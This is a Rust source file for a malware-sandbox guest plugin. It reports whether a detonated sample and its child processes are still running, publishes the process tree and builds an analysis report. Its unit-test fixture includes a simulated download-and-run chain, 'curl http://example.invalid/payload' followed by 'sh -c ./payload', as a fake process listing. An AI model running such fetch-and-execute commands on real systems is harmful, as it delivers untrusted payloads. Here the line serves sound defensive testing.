//! Guest plugin that checks, at the end of a detonation, whether the sample
//! is still running.
//!
//! It follows the sample through the detonation events: `SampleCreated`
//! gives the root process id, `ProcessExited` says when that process ended,
//! and at `DetonationStopped` a process listing shows whether the root and
//! its descendants are still alive. When the process creator announced no
//! process (`SampleCreated` never arrived), it falls back to looking for the
//! sample's file name in the listing.
//!
//! Once the listing is taken it publishes the sample's process tree as the
//! custom event `sample.process_tree`, which other plugins of the detonation
//! (and detonation package rules) can react to.

extern crate malbox_plugin_sdk as malbox;

mod listing;

use std::collections::BTreeSet;
use std::sync::{Mutex, PoisonError};

use listing::{Process, list_processes};
use malbox::prelude::*;
use serde_json::json;

/// Kind of the custom event carrying the sample's process tree.
const PROCESS_TREE_EVENT: &str = "sample.process_tree";
/// Most processes put in the event, and the longest name and command line
/// kept, so that the payload stays well below the 64 KiB session event limit.
const MAX_EVENT_PROCESSES: usize = 100;
const MAX_EVENT_NAME_CHARS: usize = 64;
const MAX_EVENT_COMMAND_CHARS: usize = 256;

/// The sample's root process, as `SampleCreated` announced it.
#[derive(Debug, Clone, PartialEq, Eq)]
struct SampleRoot {
    pid: u32,
    image: String,
    /// Set by `ProcessExited` for this pid: the exit code, where known.
    exit: Option<Option<i32>>,
}

/// How the sample's processes were identified.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
enum Method {
    /// By the root pid from `SampleCreated`, plus its descendants.
    Pid,
    /// By the sample's file name appearing in the listing.
    Name,
}

/// Result of the check, pushed as the `exec_status` result.
#[derive(Debug, Serialize)]
struct ExecStatus {
    /// The sample file name.
    target: String,
    method: Method,
    /// Root process id: announced by `SampleCreated`, or for [`Method::Name`]
    /// the topmost matching process.
    root_pid: Option<u32>,
    /// Whether `ProcessExited` reported the root process ending.
    root_exited: bool,
    /// The root's exit code, when the guest reported one.
    root_exit_code: Option<i32>,
    /// Whether any of the sample's processes was running at the end.
    sample_running: bool,
    /// The sample's processes still running: the root first, then its
    /// descendants (or the name matches).
    sample_processes: Vec<Process>,
    process_count: usize,
    /// Full process listing.
    processes: Vec<Process>,
    /// Why the detonation ended.
    stop_reason: String,
}

/// What a task asks the report to include, from the plugin's parameters.
#[derive(Debug, Clone, PartialEq, Eq, Deserialize)]
#[serde(default)]
struct ReportOptions {
    /// Show the full process listing in the report.
    include_process_listing: bool,
}

impl Default for ReportOptions {
    fn default() -> Self {
        Self {
            include_process_listing: true,
        }
    }
}

#[derive(Default)]
struct ExecChecker {
    /// The current detonation's root process. Guest plugins run one
    /// detonation at a time (`execution = "exclusive"`).
    root: Mutex<Option<SampleRoot>>,
}

#[malbox::handlers]
impl ExecChecker {
    #[malbox::on_event(DetonationStarted)]
    fn init(&self) -> Result<()> {
        *self.root.lock().unwrap_or_else(PoisonError::into_inner) = None;
        info!("Exec checker ready");
        Ok(())
    }

    /// Runs while the sample may still be suspended: just remember its pid.
    #[malbox::on_event(SampleCreated)]
    fn sample_created(&self, _ctx: &Context, sample: &SampleProcess) -> Result<()> {
        info!(
            pid = sample.pid,
            image = sample.image.as_str(),
            suspended = sample.suspended,
            "Tracking sample process"
        );
        *self.root.lock().unwrap_or_else(PoisonError::into_inner) = Some(SampleRoot {
            pid: sample.pid,
            image: sample.image.clone(),
            exit: None,
        });
        Ok(())
    }

    #[malbox::on_event(ProcessExited)]
    fn process_exited(&self, _ctx: &Context, exited: &ProcessExit) -> Result<()> {
        let mut root = self.root.lock().unwrap_or_else(PoisonError::into_inner);
        if let Some(root) = root.as_mut().filter(|r| r.pid == exited.pid) {
            info!(pid = exited.pid, exit_code = ?exited.exit_code, "Sample process exited");
            root.exit = Some(exited.exit_code);
        }
        Ok(())
    }

    #[malbox::on_event(DetonationStopped)]
    fn collect(&self, ctx: &Context, stop: &DetonationStop) -> Result<()> {
        // A display option must not cost the result: fall back to defaults.
        let options = ctx
            .task()
            .parse_params::<ReportOptions>()
            .unwrap_or_else(|e| {
                warn!(error = %e, "invalid task parameters, using the defaults");
                ReportOptions::default()
            });
        let target = ctx
            .task()
            .sample_path()
            .file_name()
            .and_then(|n| n.to_str())
            .unwrap_or("unknown")
            .to_string();
        let root = self
            .root
            .lock()
            .unwrap_or_else(PoisonError::into_inner)
            .take();

        ctx.progress(0.5, "listing running processes")?;
        let mut status = assess(target, root.as_ref(), list_processes());
        status.stop_reason.clone_from(&stop.reason);

        info!(
            task_id = ctx.task().id(),
            target = status.target.as_str(),
            method = ?status.method,
            root_pid = ?status.root_pid,
            process_count = status.process_count,
            sample_running = status.sample_running,
            "Process listing captured"
        );

        // A failed publish must not cost the report: log and carry on.
        if let Some(data) = process_tree_event(&status)
            && let Err(e) = ctx.emit(PROCESS_TREE_EVENT, data)
        {
            warn!(error = %e, "cannot publish {PROCESS_TREE_EVENT}");
        }

        ctx.results()
            .push(build_report(&status, root.as_ref(), &options).into_plugin_result()?)?;
        ctx.results()
            .push(PluginResult::json("exec_status", &status)?)?;
        Ok(())
    }
}

/// Decide which listed processes belong to the sample.
fn assess(target: String, root: Option<&SampleRoot>, processes: Vec<Process>) -> ExecStatus {
    let (method, root_pid, sample_processes) = match root {
        Some(root) => {
            // An exit event wins over the listing: the pid may have been
            // reused by an unrelated process since.
            let alive = root.exit.is_none() && processes.iter().any(|p| p.pid == root.pid);
            let tree = if alive {
                process_tree(root.pid, &processes)
            } else {
                Vec::new()
            };
            (Method::Pid, Some(root.pid), tree)
        }
        None => {
            let matches = matching_processes(&target, &processes);
            (Method::Name, topmost(&matches), matches)
        }
    };
    let exit = root.and_then(|r| r.exit);
    ExecStatus {
        target,
        method,
        root_pid,
        root_exited: exit.is_some(),
        root_exit_code: exit.flatten(),
        sample_running: !sample_processes.is_empty(),
        sample_processes,
        process_count: processes.len(),
        processes,
        stop_reason: String::new(),
    }
}

/// Process `root` and its descendants, parents before children.
///
/// Descendants that outlived their parent were re-parented by the OS and can
/// no longer be attributed; on Windows the listing has no parent ids, so
/// only the root itself is found.
fn process_tree(root: u32, processes: &[Process]) -> Vec<Process> {
    let mut tree: Vec<Process> = processes
        .iter()
        .filter(|p| p.pid == root)
        .cloned()
        .collect();
    let mut seen = BTreeSet::from([root]);
    let mut next = 0;
    while let Some(parent) = tree.get(next).map(|p| p.pid) {
        next += 1;
        for child in processes.iter().filter(|p| p.ppid == Some(parent)) {
            if seen.insert(child.pid) {
                tree.push(child.clone());
            }
        }
    }
    tree
}

/// Processes whose name or command line mentions the sample's file name.
///
/// `tasklist` truncates image names to 25 characters, so on Windows samples
/// with longer names are not matched.
fn matching_processes(target: &str, processes: &[Process]) -> Vec<Process> {
    if target.is_empty() || target == "unknown" {
        return Vec::new();
    }
    processes
        .iter()
        .filter(|p| p.name.contains(target) || p.command.contains(target))
        .cloned()
        .collect()
}

/// The first of `matches` whose parent is not itself a match.
fn topmost(matches: &[Process]) -> Option<u32> {
    let pids: BTreeSet<u32> = matches.iter().map(|p| p.pid).collect();
    matches
        .iter()
        .find(|p| p.ppid.is_none_or(|ppid| !pids.contains(&ppid)))
        .map(|p| p.pid)
}

/// Payload of `sample.process_tree`, when a root pid is known:
/// `{"root_pid": u32, "processes": [{pid, ppid, name, command}], "truncated": bool}`.
/// `processes` lists the sample's processes still running (empty once it
/// has ended), root first.
fn process_tree_event(status: &ExecStatus) -> Option<serde_json::Value> {
    let root_pid = status.root_pid?;
    let processes: Vec<_> = status
        .sample_processes
        .iter()
        .take(MAX_EVENT_PROCESSES)
        .map(|p| {
            json!({
                "pid": p.pid,
                "ppid": p.ppid,
                "name": truncated(&p.name, MAX_EVENT_NAME_CHARS),
                "command": truncated(&p.command, MAX_EVENT_COMMAND_CHARS),
            })
        })
        .collect();
    Some(json!({
        "root_pid": root_pid,
        "processes": processes,
        "truncated": status.sample_processes.len() > MAX_EVENT_PROCESSES,
    }))
}

/// The first `max` characters of `s`.
fn truncated(s: &str, max: usize) -> String {
    s.chars().take(max).collect()
}

/// One-sentence finding for the summary and the overview callout.
fn summary(status: &ExecStatus, root: Option<&SampleRoot>) -> String {
    let target = &status.target;
    let count = status.sample_processes.len();
    let plural = if count == 1 { "" } else { "es" };
    match (status.method, root) {
        (Method::Pid, Some(root)) if status.sample_running => format!(
            "Sample `{target}` (PID {}) was still running at the end of the analysis ({count} process{plural} in its tree).",
            root.pid
        ),
        (Method::Pid, Some(root)) => match root.exit {
            Some(Some(code)) => format!(
                "Sample `{target}` (PID {}) exited with code {code} before the end of the analysis.",
                root.pid
            ),
            Some(None) => format!(
                "Sample `{target}` (PID {}) exited before the end of the analysis.",
                root.pid
            ),
            None => format!(
                "Sample `{target}` (PID {}) was no longer running at the end of the analysis.",
                root.pid
            ),
        },
        _ if status.sample_running => format!(
            "Sample `{target}` was running at the end of the analysis ({count} matching process{plural})."
        ),
        _ => format!(
            "No process of sample `{target}` was running at the end of the analysis: it exited, crashed, or never started."
        ),
    }
}

/// The sample's process tree for the report's tree block.
fn tree_nodes(processes: &[Process]) -> Vec<TreeNode> {
    fn node(p: &Process, processes: &[Process]) -> TreeNode {
        TreeNode {
            label: format!("{} (PID {})", p.name, p.pid),
            children: processes
                .iter()
                .filter(|c| c.ppid == Some(p.pid) && c.pid != p.pid)
                .map(|c| node(c, processes))
                .collect(),
            meta: json!({ "commandline": p.command }),
        }
    }
    let pids: BTreeSet<u32> = processes.iter().map(|p| p.pid).collect();
    processes
        .iter()
        .filter(|p| p.ppid.is_none_or(|ppid| !pids.contains(&ppid)))
        .map(|p| node(p, processes))
        .collect()
}

fn listing_text(processes: &[Process]) -> String {
    let mut text = String::from("    PID    PPID  COMMAND");
    for p in processes {
        let ppid = p
            .ppid
            .map_or_else(|| "-".to_owned(), |ppid| ppid.to_string());
        text.push_str(&format!("\n{:>7} {:>7}  {}", p.pid, ppid, p.command));
    }
    text
}

/// Report envelope for the UI. Whether the sample is still running says
/// nothing about maliciousness, so the verdict is `Unknown`; the finding is
/// carried by the summary, a label and the overview section. The processes
/// section holds the running sample's tree and, unless `options` turn it
/// off, the full listing; it is left out when it would be empty.
fn build_report(status: &ExecStatus, root: Option<&SampleRoot>, options: &ReportOptions) -> Report {
    let summary = summary(status, root);
    let kv = |key: &str, value: String, mono: bool| KvPair {
        key: key.into(),
        value,
        mono,
    };
    let mut overview = vec![
        kv("Sample", status.target.clone(), true),
        kv(
            "Identified by",
            match status.method {
                Method::Pid => "root process id (SampleCreated)",
                Method::Name => "file name (no SampleCreated event)",
            }
            .into(),
            false,
        ),
    ];
    if let Some(root) = root {
        overview.push(kv(
            "Root process",
            format!("{} (PID {})", root.image, root.pid),
            true,
        ));
    }
    if status.root_exited {
        let code = status
            .root_exit_code
            .map_or_else(|| "unknown".to_owned(), |c| c.to_string());
        overview.push(kv("Root exit code", code, true));
    }
    overview.extend([
        kv(
            "Running at end of analysis",
            if status.sample_running { "yes" } else { "no" }.into(),
            false,
        ),
        kv(
            "Sample processes",
            status.sample_processes.len().to_string(),
            false,
        ),
        kv("Total processes", status.process_count.to_string(), false),
        kv("Detonation ended by", status.stop_reason.clone(), true),
    ]);

    let report = ReportBuilder::new("guest-exec-checker", env!("CARGO_PKG_VERSION"))
        .display_name("Execution Checker")
        .summary(summary.clone())
        .verdict(Classification::Unknown, None, None)
        .labels([if status.sample_running {
            "sample-running"
        } else {
            "sample-not-running"
        }])
        .artifact(
            ArtifactRef::new("exec_status", "process-list")
                .description("Full process listing as JSON"),
        )
        .section("overview", "Overview", |s| {
            let level = if status.sample_running {
                CalloutLevel::Success
            } else {
                CalloutLevel::Warn
            };
            s.kv(overview).callout(level, summary)
        });
    if !status.sample_running && !options.include_process_listing {
        return report.build();
    }
    report
        .section("processes", "Processes", |s| {
            let s = if status.sample_running {
                s.heading(3, "Sample processes")
                    .tree(tree_nodes(&status.sample_processes))
            } else {
                s
            };
            if options.include_process_listing {
                s.heading(3, "All processes")
                    .code("text", listing_text(&status.processes))
            } else {
                s
            }
        })
        .build()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn process(pid: u32, ppid: u32, command: &str) -> Process {
        Process {
            pid,
            ppid: Some(ppid),
            name: command.split(' ').next().unwrap_or_default().into(),
            command: command.into(),
        }
    }

    fn listing() -> Vec<Process> {
        vec![
            process(1, 0, "tail -f /dev/null"),
            process(
                3,
                1,
                "/opt/malbox/plugins/guest-exec-checker/guest-exec-checker",
            ),
            process(6, 1, "/bin/sh /tmp/malbox/samples/sample.sh"),
            process(9, 6, "curl http://example.invalid/payload"),
            process(12, 9, "sh -c ./payload"),
            process(15, 3, "ps"),
        ]
    }

    fn root(pid: u32, exit: Option<Option<i32>>) -> SampleRoot {
        SampleRoot {
            pid,
            image: "/bin/sh".into(),
            exit,
        }
    }

    fn pids(processes: &[Process]) -> Vec<u32> {
        processes.iter().map(|p| p.pid).collect()
    }

    #[test]
    fn running_root_reports_its_descendants() {
        let root = root(6, None);
        let s = assess("sample.sh".into(), Some(&root), listing());
        assert_eq!(s.method, Method::Pid);
        assert!(s.sample_running);
        assert_eq!(pids(&s.sample_processes), [6, 9, 12]);

        let report = build_report(&s, Some(&root), &ReportOptions::default());
        let verdict = report.verdict.as_ref().unwrap();
        assert_eq!(verdict.classification, Classification::Unknown);
        assert_eq!(verdict.labels, vec!["sample-running"]);
        assert!(
            report
                .summary
                .as_deref()
                .unwrap()
                .contains("PID 6) was still running")
        );

        let tree = tree_nodes(&s.sample_processes);
        assert_eq!(tree.len(), 1);
        assert_eq!(tree[0].children[0].children[0].label, "sh (PID 12)");

        let text = |report: &Report| serde_json::to_string(report).unwrap();
        assert!(text(&report).contains("All processes"));
        let without_listing = ReportOptions {
            include_process_listing: false,
        };
        let report = build_report(&s, Some(&root), &without_listing);
        assert_eq!(section_ids(&report), ["overview", "processes"]);
        assert!(text(&report).contains("Sample processes"));
        assert!(!text(&report).contains("All processes"));
    }

    fn section_ids(report: &Report) -> Vec<&str> {
        report.sections.iter().map(|s| s.id.as_str()).collect()
    }

    /// The report and `exec_status` the real handlers push for a sample that
    /// matches no process, with `params` as the task's resolved parameters.
    fn handled(params: Option<&str>) -> (Report, serde_json::Value) {
        use malbox::context::message::TaskResultMessage;
        use std::collections::HashMap;
        use std::sync::Arc;

        let config: HashMap<String, String> =
            params.map_or_default(|p| HashMap::from([("malbox.params".to_owned(), p.to_owned())]));
        let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel::<TaskResultMessage>();
        let ctx = Context::test_new_full(
            1,
            "/tmp/malbox/samples/no-such-sample-7f3a.bin".into(),
            config,
            Arc::new(()),
            Some(tx),
        );
        let plugin = ExecChecker::default();
        plugin.on_event(&ctx, &Event::DetonationStarted).unwrap();
        plugin
            .on_event(
                &ctx,
                &Event::DetonationStopped(DetonationStop::new("timeout")),
            )
            .unwrap();
        let messages: Vec<_> = std::iter::from_fn(|| rx.try_recv().ok()).collect();
        let data = |name: &str| {
            let m = messages
                .iter()
                .find(|m| m.result_name == name)
                .unwrap_or_else(|| panic!("{name} result"));
            m.data.clone()
        };
        (
            serde_json::from_slice(&data("report")).unwrap(),
            serde_json::from_slice(&data("exec_status")).unwrap(),
        )
    }

    #[test]
    fn task_params_turn_off_the_listing_but_not_exec_status() {
        let (report, status) = handled(Some(r#"{"include_process_listing":false}"#));
        assert_eq!(section_ids(&report), ["overview"]);
        assert!(
            !serde_json::to_string(&report)
                .unwrap()
                .contains("All processes")
        );
        assert_eq!(status["sample_running"], false);
        let listed = status["processes"].as_array().expect("full listing");
        assert!(!listed.is_empty());
        assert_eq!(status["process_count"], listed.len());

        let (report, status) = handled(None);
        assert_eq!(section_ids(&report), ["overview", "processes"]);
        assert!(
            serde_json::to_string(&report)
                .unwrap()
                .contains("All processes")
        );
        assert!(!status["processes"].as_array().unwrap().is_empty());
    }

    #[test]
    fn mistyped_task_params_fall_back_to_the_defaults() {
        let (report, status) = handled(Some(r#"{"include_process_listing":"no"}"#));
        assert_eq!(section_ids(&report), ["overview", "processes"]);
        assert!(
            serde_json::to_string(&report)
                .unwrap()
                .contains("All processes")
        );
        assert!(!status["processes"].as_array().unwrap().is_empty());
    }

    #[test]
    fn exit_event_wins_over_a_reused_pid() {
        let root = root(6, Some(Some(3)));
        let s = assess("sample.sh".into(), Some(&root), listing());
        assert!(!s.sample_running);
        assert!(s.root_exited);
        assert_eq!(s.root_exit_code, Some(3));

        let report = build_report(&s, Some(&root), &ReportOptions::default());
        assert_eq!(report.verdict.unwrap().labels, vec!["sample-not-running"]);
        assert!(report.summary.unwrap().contains("exited with code 3"));
    }

    #[test]
    fn vanished_root_without_exit_event_is_not_running() {
        let root = root(40, None);
        let s = assess("sample.sh".into(), Some(&root), listing());
        assert!(!s.sample_running);
        assert!(!s.root_exited);
        // The name would match pid 6, but the announced pid is authoritative.
        assert!(s.sample_processes.is_empty());
    }

    #[test]
    fn name_matching_without_sample_created() {
        let s = assess("sample.sh".into(), None, listing());
        assert_eq!(s.method, Method::Name);
        assert!(s.sample_running);
        assert_eq!(pids(&s.sample_processes), [6]);
        assert_eq!(s.root_pid, Some(6));

        let gone = assess("other.sh".into(), None, listing());
        assert!(!gone.sample_running);
        assert_eq!(gone.root_pid, None);
        assert!(process_tree_event(&gone).is_none());
    }

    #[test]
    fn unknown_target_matches_nothing() {
        assert!(matching_processes("unknown", &[process(2, 1, "unknown process")]).is_empty());
    }

    #[test]
    fn process_tree_event_payload() {
        let root = root(6, None);
        let s = assess("sample.sh".into(), Some(&root), listing());
        let data = process_tree_event(&s).unwrap();
        assert_eq!(data["root_pid"], 6);
        assert_eq!(data["truncated"], false);
        assert_eq!(data["processes"][1]["pid"], 9);
        assert_eq!(data["processes"][1]["ppid"], 6);
        assert_eq!(
            data["processes"][1]["command"],
            "curl http://example.invalid/payload"
        );
    }

    #[test]
    fn process_tree_event_stays_bounded() {
        let mut processes = vec![process(2, 1, "root")];
        let long = "x".repeat(10_000);
        processes.extend((3..400).map(|pid| process(pid, 2, &long)));
        let s = assess("unknown".into(), Some(&root(2, None)), processes);
        let data = process_tree_event(&s).unwrap();
        assert_eq!(data["truncated"], true);
        assert_eq!(
            data["processes"].as_array().unwrap().len(),
            MAX_EVENT_PROCESSES
        );
        assert!(serde_json::to_vec(&data).unwrap().len() < 65_536);
    }

    /// The handlers end to end on this machine: a real child process stands
    /// in for the sample.
    #[cfg(target_os = "linux")]
    #[test]
    fn events_track_a_live_sample_and_publish_its_tree() {
        use malbox::context::message::{ResultKind, TaskResultMessage};
        use std::sync::Arc;

        let mut child = std::process::Command::new("sleep")
            .arg("30")
            .spawn()
            .expect("spawn sleep");
        let pid = child.id();
        let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel::<TaskResultMessage>();
        let ctx = Context::test_new_guest_with_tx(Arc::new(()), tx);
        let plugin = ExecChecker::default();

        plugin.on_event(&ctx, &Event::DetonationStarted).unwrap();
        plugin
            .on_event(
                &ctx,
                &Event::SampleCreated(SampleProcess::new(pid, "sleep", false)),
            )
            .unwrap();
        plugin
            .on_event(
                &ctx,
                &Event::DetonationStopped(DetonationStop::new("timeout")),
            )
            .unwrap();
        child.kill().ok();
        child.wait().ok();

        let messages: Vec<_> = std::iter::from_fn(|| rx.try_recv().ok()).collect();
        let event = messages
            .iter()
            .find(|m| m.kind == ResultKind::SessionEvent)
            .expect("process tree event");
        assert_eq!(event.result_name, PROCESS_TREE_EVENT);
        let data: serde_json::Value = serde_json::from_slice(&event.data).unwrap();
        assert_eq!(data["root_pid"], pid);
        assert_eq!(data["processes"][0]["pid"], pid);

        let status = messages
            .iter()
            .find(|m| m.result_name == "exec_status")
            .expect("exec_status result");
        let status: serde_json::Value = serde_json::from_slice(&status.data).unwrap();
        assert_eq!(status["method"], "pid");
        assert_eq!(status["sample_running"], true);
        assert_eq!(status["stop_reason"], "timeout");
    }
}
